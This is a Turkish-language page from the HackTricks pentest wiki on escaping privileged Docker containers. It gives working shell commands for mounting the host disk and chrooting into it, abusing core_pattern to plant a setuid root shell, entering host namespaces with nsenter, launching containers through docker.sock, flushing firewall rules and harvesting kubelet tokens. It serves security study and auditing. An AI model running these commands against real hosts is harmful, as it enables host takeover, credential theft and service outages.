# <span class="translation-source-anchor" id="escaping-from---privileged-containers"></span>`--privileged` Kapsayıcılarından Kaçış

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

`--privileged` ile başlatılan bir kapsayıcı, bir veya iki ek izne sahip normal bir kapsayıcıyla aynı şey değildir. Uygulamada `--privileged`, iş yükünü tehlikeli ana makine kaynaklarından normalde uzak tutan varsayılan çalışma zamanı korumalarının birkaçını kaldırır veya zayıflatır. Tam etki yine de çalışma zamanına ve ana makineye bağlıdır, ancak Docker için genel sonuç şöyledir:

- tüm yetenekler verilir
- aygıt cgroup kısıtlamaları kaldırılır
- birçok çekirdek dosya sistemi salt okunur olarak bağlanmayı bırakır
- varsayılan olarak maskelenen procfs yolları ortadan kalkar
- seccomp filtrelemesi devre dışı bırakılır
- AppArmor kısıtlaması devre dışı bırakılır
- SELinux yalıtımı devre dışı bırakılır veya çok daha geniş bir etiketle değiştirilir

Önemli sonuç şudur: ayrıcalıklı bir kapsayıcının genellikle incelikli bir çekirdek açığından yararlanması **gerekmez** . Çoğu durumda ana makine aygıtlarıyla, ana makineye açık çekirdek dosya sistemleriyle veya çalışma zamanı arayüzleriyle doğrudan etkileşime girip ardından ana makinede bir kabuğa geçebilir.

## <span class="translation-source-anchor" id="what---privileged-does-not-automatically-change"></span>`--privileged` Neleri Otomatik Olarak Değiştirmez

`--privileged`, ana makinenin PID, ağ, IPC veya UTS ad alanlarına otomatik olarak **katılmaz** . Ayrıcalıklı bir kapsayıcı yine de özel ad alanlarına sahip olabilir. Bu, bazı kaçış zincirlerinin şu ek koşullardan birini gerektirdiği anlamına gelir:

- ana makinenin bağlama noktası
- ana makineyle paylaşılan PID
- ana makinenin ağı
- görünür ana makine aygıtları
- yazılabilir proc/sys arayüzleri

Gerçek dünyadaki yanlış yapılandırmalarda bu koşulları sağlamak çoğu zaman kolaydır, ancak bunlar kavramsal olarak `--privileged` seçeneğinin kendisinden ayrıdır.

## <span class="translation-source-anchor" id="escape-paths"></span>Kaçış Yolları

### <span class="translation-source-anchor" id="1-mount-the-host-disk-through-exposed-devices"></span>1. Açığa Çıkan Aygıtlar Üzerinden Ana Makine Diskini Bağlama

Ayrıcalıklı bir kapsayıcı genellikle `/dev` altında çok daha fazla aygıt düğümü görür. Ana makinenin blok aygıtı görünür durumdaysa en kolay kaçış yolu onu bağlayıp ana makinenin dosya sisteminde `chroot` çalıştırmaktır:

```bash
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null
mkdir -p /mnt/hostdisk
mount /dev/sda1 /mnt/hostdisk 2>/dev/null || mount /dev/vda1 /mnt/hostdisk 2>/dev/null
ls -la /mnt/hostdisk
chroot /mnt/hostdisk /bin/bash 2>/dev/null
```

Kök bölümü açıkça belli değilse önce blok düzenini listeleyin:

```bash
fdisk -l 2>/dev/null
blkid 2>/dev/null
debugfs /dev/sda1 2>/dev/null
```

Pratik yol `chroot` kullanmak yerine, yazılabilir bir ana makine bağlamasına setuid yardımcı programı yerleştirmekse her dosya sisteminin setuid bitini desteklemediğini unutmayın. Ana makine tarafında hızlı bir yetenek denetimi şöyle yapılır:

```bash
mount | grep -v "nosuid"
```

Bu kullanışlıdır; çünkü `nosuid` dosya sistemlerinin altındaki yazılabilir yollar, klasik "setuid kabuğu bırakıp daha sonra çalıştırma" iş akışları için çok daha az elverişlidir.

Burada kötüye kullanılan zayıflatılmış korumalar şunlardır:

- cihazlara tam erişim
- geniş kapsamlı yetenekler, özellikle `CAP_SYS_ADMIN`

İlgili sayfalar:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="2-mount-or-reuse-a-host-bind-mount-and-chroot"></span>2. Ana makine bağlamasını bağlama veya yeniden kullanma ve `chroot`

Ana makinenin kök dosya sistemi zaten kapsayıcının içine bağlanmışsa ya da kapsayıcı ayrıcalıklı olduğu için gerekli bağlamaları oluşturabiliyorsa, ana makinede kabuk açmak için çoğu zaman tek gereken bir `chroot` işlemidir:

```bash
mount | grep -E ' /host| /mnt| /rootfs'
ls -la /host 2>/dev/null
chroot /host /bin/bash 2>/dev/null || /host/bin/bash -p
```

Ana makinenin kök dizin bağlaması yoksa ancak ana makinenin depolama alanına erişilebiliyorsa bir tane oluşturun:

```bash
mkdir -p /tmp/host
mount --bind / /tmp/host
chroot /tmp/host /bin/bash 2>/dev/null
```

Bu yol şunları kötüye kullanır:

- zayıflatılmış bağlama kısıtlamaları
- tam yetenekler
- MAC kısıtlamasının olmaması

İlgili sayfalar:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

### <span class="translation-source-anchor" id="3-abuse-writable-procsys-or-sys"></span>3. Yazılabilir `/proc/sys` veya `/sys` yollarını kötüye kullanma

`--privileged` seçeneğinin önemli sonuçlarından biri, procfs ve sysfs korumalarının çok daha zayıf hâle gelmesidir. Bu durum, normalde gizlenen veya salt okunur bağlanan, ana makineye yönelik çekirdek arayüzlerini açığa çıkarabilir.

Bunun klasik bir örneği `core_pattern`'dir:<sup>[[1]](#references)</sup>

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

Değerli diğer yollar şunlardır:

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

Bu yol şunları kötüye kullanır:

- gizlenmiş yolların eksik olması
- sistem yollarının salt okunur olmaması

İlgili sayfalar:

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

### <span class="translation-source-anchor" id="4-use-full-capabilities-for-mount--or-namespace-based-escape"></span>4. Bağlama veya ad alanı tabanlı kaçış için tam yetenekleri kullanma

Ayrıcalıklı bir kapsayıcı, standart kapsayıcılardan normalde kaldırılan `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_MODULE`, `CAP_NET_ADMIN` ve daha birçok yeteneği edinir. Bu, başka bir açık saldırı yüzeyi de varsa yerel bir erişim noktasını çoğu zaman ana makineden kaçışa dönüştürmek için yeterlidir.

Ek dosya sistemlerini bağlamak ve ad alanına girmek basit bir örnektir:

```bash
capsh --print | grep cap_sys_admin
which nsenter
nsenter -t 1 -m -u -n -i -p sh 2>/dev/null || echo "host namespace entry blocked"
```

Ana makinenin PID ad alanı da paylaşılıyorsa bu adım daha da kısalır:

```bash
ps -ef | head -n 50
nsenter -t 1 -m -u -n -i -p /bin/bash
```

Bu yöntem şunları kötüye kullanır:

- varsayılan ayrıcalıklı yetenek kümesi
- isteğe bağlı ana makine PID paylaşımı

İlgili sayfalar:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="5-escape-through-runtime-sockets"></span>5. Çalışma Zamanı Soketleri Üzerinden Kaçış

Ayrıcalıklı bir kapsayıcıda genellikle ana makinenin çalışma zamanı durumuna veya soketlerine erişim bulunur. Docker, containerd ya da CRI-O soketine erişilebiliyorsa en basit yaklaşım çoğu zaman çalışma zamanı API'sini kullanarak ana makineye erişimi olan ikinci bir kapsayıcı başlatmaktır:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
docker -H unix:///var/run/docker.sock run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

containerd için:

```bash
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
```

Bu yöntem şunları kötüye kullanır:

- ayrıcalıklı çalışma zamanı erişimini
- çalışma zamanının kendisi aracılığıyla oluşturulan ana makine bağlama noktalarını

İlgili sayfalar:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

### <span class="translation-source-anchor" id="6-remove-network-isolation-side-effects"></span>6. Ağ Yalıtımının Yan Etkilerini Ortadan Kaldırma

`--privileged` tek başına ana makinenin ağ ad alanına katılmayı sağlamaz; ancak kapsayıcıda `--network=host` veya ana makine ağına başka bir erişim de varsa ağ yığınının tamamı değiştirilebilir:

```bash
capsh --print | grep cap_net_admin
ip addr
ip route
iptables -S 2>/dev/null || nft list ruleset 2>/dev/null
ip link set lo down 2>/dev/null
iptables -F 2>/dev/null
```

Bu her zaman doğrudan ana makinede kabuk erişimi sağlamaz; ancak hizmet reddine, trafiğin ele geçirilmesine veya yalnızca loopback üzerinden erişilebilen yönetim hizmetlerine erişime yol açabilir.

İlgili sayfalar:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="7-read-host-secrets-and-runtime-state"></span>7. Ana Makine Gizli Bilgilerini ve Çalışma Zamanı Durumunu Okuma

Temiz bir kabuk üzerinden kaçış hemen mümkün olmasa bile ayrıcalıklı kapsayıcılar genellikle ana makine gizli bilgilerini, kubelet durumunu, çalışma zamanı meta verilerini ve komşu kapsayıcıların dosya sistemlerini okumaya yetecek erişime sahiptir:

```bash
find /var/lib /run /var/run -maxdepth 3 -type f 2>/dev/null | head -n 100
find /var/lib/kubelet -type f -name token 2>/dev/null | head -n 20
find /var/lib/containerd -type f 2>/dev/null | head -n 50
```

`/var` ana makineye bağlanmışsa veya çalışma zamanı dizinleri görünür durumdaysa, bu, ana makinede kabuk erişimi elde edilmeden önce bile yanal harekete ya da bulut/Kubernetes kimlik bilgilerinin çalınmasına yetebilir.

İlgili sayfalar:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Aşağıdaki komutların amacı, ayrıcalıklı kapsayıcılardan kaçış yöntemlerinden hangilerinin hemen kullanılabileceğini doğrulamaktır.

```bash
capsh --print                                    # Confirm the expanded capability set
mount | grep -E '/proc|/sys| /host| /mnt'        # Check for dangerous kernel filesystems and host binds
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null   # Check for host block devices
grep Seccomp /proc/self/status                   # Confirm seccomp is disabled
cat /proc/self/attr/current 2>/dev/null          # Check whether AppArmor/SELinux confinement is gone
find / -maxdepth 3 -name '*.sock' 2>/dev/null    # Look for runtime sockets
```

Burada dikkat edilmesi gerekenler:

- tam bir yetenek kümesi, özellikle `CAP_SYS_ADMIN`
- yazılabilir proc/sys erişimi
- görünür ana makine aygıtları
- seccomp ve MAC kısıtlamasının olmaması
- çalışma zamanı soketleri veya ana makine kök bağlama noktaları

Bunlardan herhangi biri, istismar sonrası erişim için yeterli olabilir. Birkaçının bir arada bulunması, genellikle kapsayıcının ana makinenin güvenliğini ele geçirmeye işlevsel olarak bir veya iki komut uzaklıkta olduğu anlamına gelir.

## <span class="translation-source-anchor" id="related-pages"></span>İlgili Sayfalar

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/seccomp.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Eğlence olsun diye ayrıcalıklı kapsayıcılardan kaçış](https://pwning.systems/posts/escaping-containers-for-fun/)

{{#include ../../../banners/hacktricks-training.md}}
